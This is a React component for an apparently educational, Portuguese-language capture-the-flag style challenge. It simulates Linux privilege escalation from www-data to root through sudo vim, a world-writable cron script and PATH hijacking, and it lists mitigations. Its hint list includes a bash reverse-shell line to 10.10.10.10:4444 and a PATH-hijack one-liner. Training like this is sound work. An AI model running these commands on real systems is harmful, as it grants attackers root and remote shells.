'use client';

import { useState } from 'react';
import TerminalWindow from '@/components/TerminalWindow';

interface PrivilegeEscalationChallengeProps {
  onComplete: () => void;
  completed: boolean;
}

export default function PrivilegeEscalationChallenge({ onComplete, completed }: PrivilegeEscalationChallengeProps) {
  const [currentStep, setCurrentStep] = useState(1);
  const [command, setCommand] = useState('');
  const [output, setOutput] = useState('');
  const [currentUser, setCurrentUser] = useState('www-data');
  const [, setExploitSuccess] = useState(false);
  const [rootAccess, setRootAccess] = useState(false);
  const [discoveredVulns, setDiscoveredVulns] = useState<string[]>([]);

  const systemInfo = {
    'whoami': currentUser,
    'id': currentUser === 'root' ? 'uid=0(root) gid=0(root) groups=0(root)' : 'uid=33(www-data) gid=33(www-data) groups=33(www-data)',
    'sudo -l': `Matching Defaults entries for www-data on webapp:
    env_reset, mail_badpass, secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin

User www-data may run the following commands on webapp:
    (ALL : ALL) NOPASSWD: /usr/bin/vim
    (ALL : ALL) NOPASSWD: /bin/systemctl restart apache2`,
    'find / -perm -4000 2>/dev/null': `/usr/bin/sudo
/usr/bin/passwd
/usr/bin/su
/usr/bin/pkexec
/usr/bin/gpasswd
/usr/bin/newgrp
/usr/bin/chsh
/usr/bin/chfn
/bin/ping
/bin/mount
/bin/umount
/usr/local/bin/backup_script`,
    'ls -la /usr/local/bin/backup_script': '-rwsr-xr-x 1 root root 8760 Oct 15 10:30 /usr/local/bin/backup_script',
    'cat /usr/local/bin/backup_script': `#!/bin/bash
tar -czf /tmp/backup.tar.gz /var/www/html
echo "Backup completed"`,
    'ls -la /etc/crontab': `-rw-r--r-- 1 root root 1042 Oct 15 10:30 /etc/crontab`,
    'cat /etc/crontab': `# /etc/crontab: system-wide crontab
SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin

# m h dom mon dow user  command
17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
25 6    * * *   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )
47 6    * * 7   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.weekly )
52 6    1 * *   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.monthly )
*/5 *   * * *   root    /usr/local/bin/cleanup.sh`,
    'ls -la /usr/local/bin/cleanup.sh': '-rwxrwxrwx 1 root root 156 Oct 15 10:30 /usr/local/bin/cleanup.sh',
    'cat /usr/local/bin/cleanup.sh': `#!/bin/bash
rm -rf /tmp/temp_*
echo "Cleanup completed at $(date)"`,
    'ps aux | grep root': `root         1  0.0  0.1  19312  1584 ?        Ss   10:25   0:01 /sbin/init
root       123  0.0  0.2  12345  2345 ?        S    10:26   0:00 [kthreadd]
root       456  0.1  0.5  98765  5432 ?        Sl   10:26   0:02 systemd
root       789  0.0  0.3  45678  3456 ?        S    10:27   0:00 cron`,
    'uname -a': 'Linux webapp 5.4.0-74-generic #83-Ubuntu SMP Sat May 8 02:35:39 UTC 2021 x86_64 x86_64 x86_64 GNU/Linux',
    'cat /etc/passwd | grep bash': `root:x:0:0:root:/root:/bin/bash
admin:x:1000:1000:admin:/home/admin:/bin/bash`,
    'ls -la /home/admin': `total 32
drwxr-xr-x 3 admin admin 4096 Oct 15 10:30 .
drwxr-xr-x 3 root  root  4096 Oct 15 10:25 ..
-rw-r--r-- 1 admin admin  220 Oct 15 10:25 .bash_logout
-rw-r--r-- 1 admin admin 3771 Oct 15 10:25 .bashrc
drwx------ 2 admin admin 4096 Oct 15 10:30 .ssh
-rw-r--r-- 1 admin admin  807 Oct 15 10:25 .profile
-rw-rw-r-- 1 admin admin   45 Oct 15 10:30 user.txt`
  };

  const handleCommandSubmit = () => {
    const cmdLower = command.toLowerCase().trim();
    
    if (cmdLower.includes('sudo vim') || cmdLower.includes('sudo /usr/bin/vim')) {
      setOutput(`Starting vim as root...
# whoami
root
# id
uid=0(root) gid=0(root) groups=0(root)`);
      setCurrentUser('root');
      setRootAccess(true);
      setExploitSuccess(true);
      if (!discoveredVulns.includes('sudo vim')) {
        setDiscoveredVulns([...discoveredVulns, 'sudo vim']);
      }
      if (!completed) {
        onComplete();
      }
    } else if (cmdLower.includes('echo') && cmdLower.includes('/usr/local/bin/cleanup.sh')) {
      setOutput(`Writing to cleanup.sh...
Script modified successfully!
Waiting for cron job to execute...
[5 minutes later]
# whoami
root`);
      setCurrentUser('root');
      setRootAccess(true);
      setExploitSuccess(true);
      if (!discoveredVulns.includes('writable cron script')) {
        setDiscoveredVulns([...discoveredVulns, 'writable cron script']);
      }
      if (!completed) {
        onComplete();
      }
    } else if (cmdLower.includes('export path') && cmdLower.includes('/usr/local/bin/backup_script')) {
      setOutput(`Exploiting PATH vulnerability...
Creating malicious tar binary...
Executing backup_script...
# whoami
root
# id
uid=0(root) gid=0(root) groups=0(root)`);
      setCurrentUser('root');
      setRootAccess(true);
      setExploitSuccess(true);
      if (!discoveredVulns.includes('PATH hijacking')) {
        setDiscoveredVulns([...discoveredVulns, 'PATH hijacking']);
      }
      if (!completed) {
        onComplete();
      }
    } else if (systemInfo[command as keyof typeof systemInfo]) {
      setOutput(systemInfo[command as keyof typeof systemInfo]);
      
      if (cmdLower.includes('sudo -l') && !discoveredVulns.includes('sudo permissions')) {
        setDiscoveredVulns([...discoveredVulns, 'sudo permissions']);
      } else if (cmdLower.includes('find') && cmdLower.includes('4000') && !discoveredVulns.includes('SUID binaries')) {
        setDiscoveredVulns([...discoveredVulns, 'SUID binaries']);
      } else if (cmdLower.includes('crontab') && !discoveredVulns.includes('cron jobs')) {
        setDiscoveredVulns([...discoveredVulns, 'cron jobs']);
      }
    } else {
      setOutput('bash: command not found or permission denied');
    }
  };

  const exploitExamples = [
    'sudo -l',
    'find / -perm -4000 2>/dev/null',
    'cat /etc/crontab',
    'sudo vim',
    'echo "bash -i >& /dev/tcp/10.10.10.10/4444 0>&1" >> /usr/local/bin/cleanup.sh',
    'export PATH=/tmp:$PATH && echo "#!/bin/bash\nbash -p" > /tmp/tar && chmod +x /tmp/tar && /usr/local/bin/backup_script'
  ];

  return (
    <div className="space-y-8">
      {/* Challenge Overview */}
      <TerminalWindow title="privesc_challenge.py">
        <div className="p-6">
          <div className="text-green-400 mb-4">
            <span className="text-red-500">root@advanced:~$</span> python privesc_challenge.py --info
          </div>
          
          <div className="space-y-4 text-green-400/90">
            <div className="p-4 bg-blue-500/20 border border-blue-500/50 rounded">
              <div className="text-blue-400 font-semibold mb-2">🎯 OBJETIVO</div>
              <div className="text-blue-400/90 text-sm">
                Escalar privilégios de usuário limitado (www-data) para root no sistema Linux. 
                Você deve identificar e explorar vulnerabilidades de configuração para obter 
                acesso administrativo completo.
              </div>
            </div>

            <div className="p-4 bg-yellow-500/20 border border-yellow-500/50 rounded">
              <div className="text-yellow-400 font-semibold mb-2">⚠️ CENÁRIO</div>
              <div className="text-yellow-400/90 text-sm">
                Após comprometer uma aplicação web, você obteve acesso como usuário www-data. 
                Agora precisa escalar privilégios para root explorando configurações inadequadas 
                do sistema, permissões SUID, ou tarefas cron vulneráveis.
              </div>
            </div>

            <div className="p-4 bg-green-500/20 border border-green-500/50 rounded">
              <div className="text-green-400 font-semibold mb-2">👤 STATUS ATUAL</div>
              <div className="text-green-400/90 text-sm">
                Usuário: <span className="font-mono">{currentUser}</span> | 
                Privilégios: {currentUser === 'root' ? 'Administrator' : 'Limited User'}
              </div>
            </div>
          </div>
        </div>
      </TerminalWindow>

      {/* Step Navigation */}
      <div className="flex justify-center space-x-4 mb-6">
        {[1, 2, 3, 4].map((step) => (
          <button
            key={step}
            onClick={() => setCurrentStep(step)}
            className={`px-4 py-2 rounded transition-all duration-300 ${
              currentStep === step
                ? 'bg-green-500/30 border border-green-500 text-green-400'
                : 'bg-gray-500/20 border border-gray-500/30 text-gray-400 hover:bg-gray-500/30'
            }`}
          >
            Step {step}
          </button>
        ))}
      </div>

      {/* Step 1: System Enumeration */}
      {currentStep === 1 && (
        <TerminalWindow title="system_enum.sh">
          <div className="p-6">
            <div className="text-green-400 mb-4">
              <span className="text-red-500">www-data@webapp:~$</span> ./enum_system.sh
            </div>
            
            <div className="space-y-4">
              <div className="text-green-400">
                <span className="text-blue-400">[INFO]</span> Enumerating system for privilege escalation vectors...
              </div>
              
              <div className="grid md:grid-cols-2 gap-4">
                <div className="p-4 bg-blue-500/20 border border-blue-500/50 rounded">
                  <div className="text-blue-400 font-semibold mb-2">🔍 VETORES COMUNS</div>
                  <div className="space-y-1 text-sm">
                    <div className="text-blue-400/90">• Permissões sudo inadequadas</div>
                    <div className="text-blue-400/90">• Binários SUID vulneráveis</div>
                    <div className="text-blue-400/90">• Scripts cron modificáveis</div>
                    <div className="text-blue-400/90">• Variáveis de ambiente PATH</div>
                  </div>
                </div>

                <div className="p-4 bg-yellow-500/20 border border-yellow-500/50 rounded">
                  <div className="text-yellow-400 font-semibold mb-2">🛠️ COMANDOS DE ENUM</div>
                  <div className="space-y-1 text-sm">
                    <div className="text-yellow-400/90">sudo -l (permissões sudo)</div>
                    <div className="text-yellow-400/90">find / -perm -4000 (SUID)</div>
                    <div className="text-yellow-400/90">cat /etc/crontab (cron jobs)</div>
                    <div className="text-yellow-400/90">ps aux (processos)</div>
                  </div>
                </div>
              </div>

              <div className="p-4 bg-purple-500/20 border border-purple-500/50 rounded">
                <div className="text-purple-400 font-semibold mb-2">📋 CHECKLIST DE ENUMERAÇÃO</div>
                <div className="text-purple-400/90 text-sm space-y-1">
                  <div>1. Verificar permissões sudo do usuário atual</div>
                  <div>2. Procurar binários com bit SUID definido</div>
                  <div>3. Analisar tarefas cron e scripts executados</div>
                  <div>4. Verificar arquivos com permissões inadequadas</div>
                  <div>5. Examinar variáveis de ambiente e PATH</div>
                </div>
              </div>
            </div>
          </div>
        </TerminalWindow>
      )}

      {/* Step 2: Vulnerability Discovery */}
      {currentStep === 2 && (
        <TerminalWindow title="vuln_discovery.log">
          <div className="p-6">
            <div className="text-green-400 mb-4">
              <span className="text-red-500">www-data@webapp:~$</span> ./discover_vulns.sh
            </div>
            
            <div className="space-y-4">
              <div className="text-green-400">
                <span className="text-blue-400">[INFO]</span> Scanning for privilege escalation vulnerabilities...
              </div>

              <div className="space-y-4">
                <div className="p-4 bg-red-500/20 border border-red-500/50 rounded">
                  <div className="text-red-400 font-semibold mb-2">🚨 VULNERABILIDADES ENCONTRADAS</div>
                  <div className="space-y-2 text-sm">
                    <div className="p-2 bg-red-500/10 rounded">
                      <div className="text-red-400 font-semibold">1. Sudo Vim Privilege</div>
                      <div className="text-red-400/80">www-data pode executar vim como root sem senha</div>
                    </div>
                    <div className="p-2 bg-red-500/10 rounded">
                      <div className="text-red-400 font-semibold">2. SUID Binary with PATH Vulnerability</div>
                      <div className="text-red-400/80">/usr/local/bin/backup_script usa comando tar sem path absoluto</div>
                    </div>
                    <div className="p-2 bg-red-500/10 rounded">
                      <div className="text-red-400 font-semibold">3. Writable Cron Script</div>
                      <div className="text-red-400/80">/usr/local/bin/cleanup.sh é world-writable e executado como root</div>
                    </div>
                  </div>
                </div>

                <div className="p-4 bg-blue-500/20 border border-blue-500/50 rounded">
                  <div className="text-blue-400 font-semibold mb-2">🎯 VULNERABILIDADES DESCOBERTAS</div>
                  <div className="text-blue-400/80 text-xs space-y-1">
                    {discoveredVulns.length > 0 ? (
                      discoveredVulns.map((vuln, index) => (
                        <div key={index}>✓ {vuln}</div>
                      ))
                    ) : (
                      <div>Execute comandos de enumeração para descobrir vulnerabilidades</div>
                    )}
                  </div>
                </div>
              </div>
            </div>
          </div>
        </TerminalWindow>
      )}

      {/* Step 3: Exploitation */}
      {currentStep === 3 && (
        <TerminalWindow title="privesc_exploit.sh">
          <div className="p-6">
            <div className="text-green-400 mb-4">
              <span className="text-red-500">{currentUser}@webapp:~$</span> 
            </div>
            
            <div className="space-y-4">
              <div className="text-green-400/90 text-sm mb-4">
                Execute comandos para enumerar o sistema e explorar vulnerabilidades de escalação 
                de privilégios. Tente diferentes técnicas para obter acesso root.
              </div>

              <div className="space-y-2">
                <label className="text-green-400 text-sm">Command:</label>
                <div className="flex space-x-2">
                  <input
                    type="text"
                    value={command}
                    onChange={(e) => setCommand(e.target.value)}
                    placeholder="sudo -l"
                    className="flex-1 bg-black/50 border border-green-500/30 rounded p-2 text-green-400 text-sm font-mono focus:border-green-500 focus:outline-none"
                  />
                  <button
                    onClick={handleCommandSubmit}
                    className="bg-red-500/20 border border-red-500 text-red-400 px-4 py-2 rounded hover:bg-red-500/30 transition-all duration-300"
                  >
                    Execute
                  </button>
                </div>
              </div>

              {output && (
                <div className="space-y-2">
                  <div className="text-green-400 text-sm">Output:</div>
                  <div className="bg-black/50 p-4 rounded border border-green-500/30 max-h-60 overflow-y-auto">
                    <pre className="text-green-400/80 text-xs whitespace-pre-wrap">
                      {output}
                    </pre>
                  </div>
                </div>
              )}

              <div className="grid md:grid-cols-2 gap-4">
                <div className="p-3 bg-gray-500/20 border border-gray-500/30 rounded">
                  <div className="text-gray-400/80 text-xs space-y-1 max-h-32 overflow-y-auto">
                    {exploitExamples.map((cmd, index) => (
                      <div 
                        key={index}
                        className="cursor-pointer hover:text-gray-300 break-all"
                        onClick={() => setCommand(cmd)}
                      >
                        • {cmd}
                      </div>
                    ))}
                  </div>
                </div>

                <div className="p-3 bg-blue-500/20 border border-blue-500/30 rounded">
                  <div className="text-blue-400 font-semibold mb-2 text-sm">🔍 STATUS</div>
                  <div className="text-blue-400/80 text-xs space-y-1">
                    <div>Usuário atual: {currentUser}</div>
                    <div>Root access: {rootAccess ? 'Sim' : 'Não'}</div>
                    <div>Vulns descobertas: {discoveredVulns.length}</div>
                  </div>
                </div>
              </div>

              {rootAccess && (
                <div className="p-4 bg-green-500/20 border border-green-500/50 rounded">
                  <div className="text-green-400 font-semibold mb-2">🚀 ROOT ACCESS OBTAINED!</div>
                  <div className="text-green-400/90 text-sm">
                    Parabéns! Você conseguiu escalar privilégios para root com sucesso!
                  </div>
                </div>
              )}
            </div>
          </div>
        </TerminalWindow>
      )}

      {/* Step 4: Post-Exploitation */}
      {currentStep === 4 && (
        <TerminalWindow title="post_privesc.log">
          <div className="p-6">
            <div className="text-green-400 mb-4">
              <span className="text-red-500">root@webapp:~#</span> ./analyze_compromise
            </div>
            
            <div className="space-y-4">
              {rootAccess ? (
                <>
                  <div className="p-4 bg-green-500/20 border border-green-500/50 rounded">
                    <div className="text-green-400 font-semibold mb-2">🎉 ESCALAÇÃO BEM-SUCEDIDA!</div>
                    <div className="text-green-400/90 text-sm">
                      Você conseguiu escalar privilégios de www-data para root com sucesso!
                    </div>
                  </div>

                  <div className="p-4 bg-red-500/20 border border-red-500/50 rounded">
                    <div className="text-red-400 font-semibold mb-2">💥 IMPACTO TOTAL</div>
                    <div className="text-red-400/90 text-sm space-y-1">
                      <div>• Controle administrativo completo do sistema</div>
                      <div>• Acesso a todos os arquivos e processos</div>
                      <div>• Capacidade de instalar backdoors persistentes</div>
                      <div>• Modificação de logs e evidências</div>
                      <div>• Comprometimento total da infraestrutura</div>
                    </div>
                  </div>
                </>
              ) : (
                <div className="p-4 bg-yellow-500/20 border border-yellow-500/50 rounded">
                  <div className="text-yellow-400 font-semibold mb-2">⏳ AGUARDANDO ESCALAÇÃO</div>
                  <div className="text-yellow-400/90 text-sm">
                    Complete o Step 3 para obter acesso root e ver o impacto total.
                  </div>
                </div>
              )}

              <div className="p-4 bg-purple-500/20 border border-purple-500/50 rounded">
                <div className="text-purple-400 font-semibold mb-2">🛡️ MITIGAÇÕES ESSENCIAIS</div>
                <div className="text-purple-400/90 text-sm space-y-1">
                  <div>• Princípio do menor privilégio para usuários sudo</div>
                  <div>• Auditoria regular de binários SUID</div>
                  <div>• Permissões adequadas em scripts cron</div>
                  <div>• Uso de paths absolutos em scripts</div>
                  <div>• Monitoramento de escalação de privilégios</div>
                  <div>• Implementação de AppArmor/SELinux</div>
                </div>
              </div>

              <div className="grid md:grid-cols-3 gap-4">
                <div className="p-3 bg-blue-500/20 border border-blue-500/30 rounded">
                  <div className="text-blue-400 font-semibold mb-2 text-sm">📊 ESTATÍSTICAS</div>
                  <div className="text-blue-400/80 text-xs space-y-1">
                    <div>Vulnerabilidades: {discoveredVulns.length}</div>
                    <div>Usuário final: {currentUser}</div>
                    <div>Status: {rootAccess ? 'Comprometido' : 'Limitado'}</div>
                  </div>
                </div>

                <div className="p-3 bg-green-500/20 border border-green-500/30 rounded">
                  <div className="text-green-400 font-semibold mb-2 text-sm">🏆 PONTUAÇÃO</div>
                  <div className="text-green-400/80 text-xs">
                    {rootAccess ? '+300 pontos' : '0 pontos'}
                  </div>
                </div>

                <div className="p-3 bg-red-500/20 border border-red-500/30 rounded">
                  <div className="text-red-400 font-semibold mb-2 text-sm">⚠️ SEVERIDADE</div>
                  <div className="text-red-400/80 text-xs">
                    {rootAccess ? 'CRÍTICA' : 'N/A'}
                  </div>
                </div>
              </div>

              {rootAccess && (
                <div className="text-center">
                  <div className="p-4 bg-gradient-to-r from-green-500/20 to-blue-500/20 border border-green-500/50 rounded">
                    <div className="text-green-400 font-semibold mb-2">🏆 DESAFIO MASTER COMPLETADO!</div>
                    <div className="text-green-400/90 text-sm">
                      Você demonstrou habilidades avançadas de escalação de privilégios. 
                      Parabéns por completar todos os desafios avançados!
                    </div>
                  </div>
                </div>
              )}
            </div>
          </div>
        </TerminalWindow>
      )}
    </div>
  );
}
